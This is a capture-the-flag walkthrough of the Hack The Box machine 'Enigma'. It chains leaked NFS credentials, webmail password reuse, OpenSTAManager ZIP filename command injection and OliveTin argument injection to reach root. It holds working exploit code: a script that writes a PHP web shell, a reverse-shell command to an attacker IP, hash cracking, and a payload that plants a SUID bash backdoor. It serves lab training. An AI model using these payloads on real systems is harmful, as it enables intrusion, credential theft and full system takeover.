# HackTheBox: Enigma Write-up

> Hack The Box / CTF write-up — Easy Linux machine (retired)  
> Flag values have been intentionally removed.

This write-up covers the mainline Hack The Box machine **Enigma** (Easy, Linux): an exposed NFS onboarding share, webmail credential reuse, authenticated command injection in OpenSTAManager, and a root-run OliveTin action vulnerable to command injection.

## Enumeration

An initial Nmap scan against the target reveals SSH, HTTP, mail services (POP3/IMAP) and NFS:

```bash
nmap -sCV 10.129.XXX.XXX -Pn -n --min-rate 3000
```

```text
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://enigma.htb/
110/tcp  open  pop3     Dovecot pop3d
111/tcp  open  rpcbind  2-4 (RPC #100000)
143/tcp  open  imap     Dovecot imapd (Ubuntu)
993/tcp  open  ssl/imap Dovecot imapd (Ubuntu)
995/tcp  open  ssl/pop3 Dovecot pop3d
2049/tcp open  nfs_acl  3 (RPC #100227)
```

The HTTP service redirects to `http://enigma.htb/`, so the hostname is added to `/etc/hosts`:

```bash
echo "10.129.XXX.XXX enigma.htb" | sudo tee -a /etc/hosts
```

Subdomain and directory fuzzing return nothing, so the other exposed services are enumerated instead.

## NFS Enumeration

Querying the NFS exports shows a share that is world-mountable (`*`):

```bash
showmount -e enigma.htb
```

```text
Export list for enigma.htb:
/srv/nfs/onboarding *
```

```bash
sudo mkdir -p /mnt/enigma_nfs
sudo mount -t nfs enigma.htb:/srv/nfs/onboarding /mnt/enigma_nfs
ls -la /mnt/enigma_nfs
```

```text
-rw-r--r-- 1 root root 1751 Feb 20  2026 New_Employee_Access.pdf
```

The PDF is an onboarding document for a new employee, Kevin, and discloses temporary webmail credentials:

```text
URL:      http://mail001.enigma.htb
Username: kevin
Password: Enigma2024!
```

The mail vhost is added locally:

```bash
echo "10.129.XXX.XXX mail001.enigma.htb" | sudo tee -a /etc/hosts
```

## Mail Enumeration — Roundcube / IMAP

`mail001.enigma.htb` serves **Roundcube 1.6.16**, which is up to date, so the mailboxes are read directly over IMAP with the leaked credentials.

```bash
curl -k 'imaps://enigma.htb/INBOX?ALL' --user kevin:Enigma2024!
# * SEARCH 1
curl -k 'imaps://enigma.htb/INBOX;MAILINDEX=1' --user kevin:Enigma2024!
```

Kevin's inbox contains a welcome message from `sarah@enigma.htb` (Accounts department), which reveals a second username: `sarah`.

### Password Reuse

The onboarding password is a temporary initial credential, so it is worth trying against the other known account. Sarah reused the same password:

```bash
curl -k 'imaps://enigma.htb/INBOX;MAILINDEX=1' --user sarah:Enigma2024!
```

Sarah's inbox contains a reply from IT Support to her OpenSTAManager access request:

```text
URL: http://support_001.enigma.htb
Username: admin
Password: Ne3s4rtars78s
```

```bash
echo "10.129.XXX.XXX support_001.enigma.htb" | sudo tee -a /etc/hosts
```

## Initial Foothold — OpenSTAManager P7M Command Injection (CVE-2025-69212)

`support_001.enigma.htb` runs **OpenSTAManager 2.9.8**, and the `admin` credentials grant access to it.

OpenSTAManager `<= 2.9.8` is affected by **CVE-2025-69212**, an authenticated command injection in P7M invoice processing:

- The `Importazione FE` (electronic invoice import) feature accepts `*.zip` uploads based on the outer filename, and extracts the archive directly into the import directory with a plain `ZipArchive::extractTo()` — internal ZIP entry names are attacker-controlled.
- Any extracted file ending in `.p7m` is passed to `XML::decodeP7M()`, which builds an OpenSSL command using the file path.
- A ZIP entry whose name breaks out of the quoted argument therefore executes an arbitrary shell command as the web server user.

The crafted entry name has the shape:

```text
invoice.p7m"; <command>; echo ".p7m
```


```python
# make_exploit.py
import zipfile
cmd = "cd files && echo '<?php system($_GET[\"c\"]); ?>' > SHELL.php"
malicious_filename = f'invoice.p7m";{cmd};echo ".p7m'
with zipfile.ZipFile('exploit.zip', 'w') as zf:
    zf.writestr(malicious_filename, b"DUMMY_P7M_CONTENT")
```

After uploading `exploit.zip` through the invoice import page, the response may show an XML parsing error — that is expected, since the injected command runs during P7M decoding.

```bash
curl "http://support_001.enigma.htb/files/SHELL.php?c=id"
```

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

A reverse shell can be triggered through the web shell, or with a public CVE-2025-69212 PoC:

```bash
nc -lvnp 4444
python3 exploit.py -t http://support_001.enigma.htb -u admin -p 'Ne3s4rtars78s' --reverse-shell 10.10.XXX.XXX 4444
```

```text
connect to [10.10.XXX.XXX] from (UNKNOWN) [10.129.XXX.XXX] 56256
www-data@enigma:~/html/openstamanager$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## User Ownership

```bash
www-data@enigma:~/html/openstamanager$ ls -al /home
```

```text
drwxr-x---  4 haris haris 4096 Jun 23 14:21 haris
drwxr-x---  2 it    it    4096 Jun 23 14:14 it
drwxr-x---  3 kevin kevin 4096 Jun 23 14:14 kevin
drwxr-x---  3 sarah sarah 4096 Jun 23 14:14 sarah
```

The OpenSTAManager configuration file contains database credentials:

```bash
www-data@enigma:~/html/openstamanager$ grep -i -r password config.*
```

```php
// config.inc.php
$db_host = 'localhost';
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
$db_name = 'openstamanager';
```

Dumping the application users from `zz_users`:

```bash
mysql -u brollin -p'Fri3nds@9099' openstamanager -e "SELECT id, username, password FROM zz_users;"
```

```text
+----+----------+--------------------------------------------------------------+
| id | username | password                                                     |
+----+----------+--------------------------------------------------------------+
|  1 | admin    | $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu |
|  2 | haris    | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC |
+----+----------+--------------------------------------------------------------+
```

```bash
hashcat -m 3200 hashes.txt rockyou.txt
# $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC:bestfriends
```

The recovered password works for the local user `haris`:

```bash
www-data@enigma:~/html/openstamanager$ su - haris
Password: bestfriends
haris@enigma:~$ id
uid=1000(haris) gid=1000(haris) groups=1000(haris),100(users)
haris@enigma:~$ ls
mail  user.txt
```

SSH only accepts `publickey` authentication, so a key pair is installed for `haris`:

```bash
haris@enigma:~$ ssh-keygen
haris@enigma:~/.ssh$ cat id_ed25519.pub > authorized_keys
haris@enigma:~/.ssh$ chmod 600 authorized_keys
```

The private key is copied to the attacker machine:

```bash
ssh -i haris-id_ed25519 haris@enigma.htb
haris@enigma:~$ cat user.txt
# User flag obtained.
```

## Privilege Escalation — OliveTin Command Injection (CVE-2026-27626)

### Local Enumeration

`haris` cannot run `sudo`, and the SUID binaries are the standard ones. Checking listening sockets reveals a service bound to localhost:

```bash
haris@enigma:~$ ss -tulpn
```

```text
tcp   LISTEN 0  4096  127.0.0.1:1337  0.0.0.0:*
```

```bash
haris@enigma:~$ ps -eo user,pid,cmd | grep -i '[o]livet'
root        1468 /usr/local/bin/OliveTin
```

The service is **OliveTin 3000.10.0**, an admin panel that exposes predefined shell commands as web actions, and it runs as **root**.

### OliveTin Configuration

```bash
haris@enigma:/etc/OliveTin$ cat config.yaml
```

```yaml
  - title: Backup Database
    id: backup_database
    icon: "⛁"
    shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
    popupOnStart: execution-dialog
    arguments:
      - name: db_user
        type: ascii_identifier
        default: backup_svc
      - name: db_pass
        type: password
      - name: db_name
        type: ascii_identifier
        default: production
```

Guest access is allowed (`authRequireGuestsToLogin: false`). In OliveTin `<= 3000.10.0` (**CVE-2026-27626**), arguments of type `password` are not treated as unsafe for `shell` actions and are not restricted by the type check, so shell metacharacters survive validation and are expanded inside the single quotes of `-p'{{ db_pass }}'`.

The payload closes the quote, runs a command, and comments out the rest:

```text
db_pass = x' ; <command> ; #
-> mysqldump -u backup_svc -p'x' ; <command> ; #' production > /opt/backups/backup.sql
```

### Accessing the Dashboard

Since OliveTin only listens on localhost, it is forwarded over SSH:

```bash
ssh -i haris-id_ed25519 -L 1337:127.0.0.1:1337 haris@enigma.htb
```

The dashboard at `http://127.0.0.1:1337/` lists the available actions, including **Backup Database**.

### Exploitation

A proof payload confirming root execution:

```text
db_pass = x' ; id ; #
```

To get a root shell, an SUID copy of bash is installed through the `StartActionAndWait` API:

```bash
actionId='backup_database'
cmd="install -m 4755 /bin/bash /tmp/.bs"
cat > /tmp/backdoor.json <<JSON
{
  "actionId": "$actionId",
  "arguments": [
    {"name": "db_user", "value": "backup_svc"},
    {"name": "db_pass", "value": "x' ; $cmd ; #"},
    {"name": "db_name", "value": "production"}
  ]
}
JSON
curl -s -X POST \
  -H 'Content-Type: application/json' \
  --data @/tmp/backdoor.json \
  http://127.0.0.1:1337/api/olivetin.api.v1.OliveTinApiService/StartActionAndWait
```

```bash
haris@enigma:~$ ls -la /tmp/.bs
-rwsr-xr-x  1 root  root  1446024 Jun 28 05:23 /tmp/.bs
haris@enigma:~$ /tmp/.bs -p
.bs-5.2# id
uid=1000(haris) gid=1000(haris) euid=0(root) groups=1000(haris),100(users)
.bs-5.2# cat /root/root.txt
# Root flag obtained.
```


## Attack Path

```text
Nmap (22, 80, 110, 111, 143, 993, 995, 2049)
  ↓
enigma.htb
  ↓
NFS export /srv/nfs/onboarding (*)
  ↓
New_Employee_Access.pdf -> kevin:Enigma2024!
  ↓
IMAP / Roundcube -> welcome mail from sarah
  ↓
Password reuse -> sarah:Enigma2024!
  ↓
IT mail -> OpenSTAManager admin:Ne3s4rtars78s
  ↓
support_001.enigma.htb (OpenSTAManager 2.9.8)
  ↓
CVE-2025-69212 malicious ZIP / .p7m filename injection
  ↓
www-data shell
  ↓
config.inc.php -> brollin / Fri3nds@9099
  ↓
zz_users bcrypt -> haris:bestfriends
  ↓
su haris + SSH key -> user.txt
  ↓
127.0.0.1:1337 OliveTin 3000.10.0 (root)
  ↓
CVE-2026-27626 db_pass command injection
  ↓
SUID bash -> root.txt
```


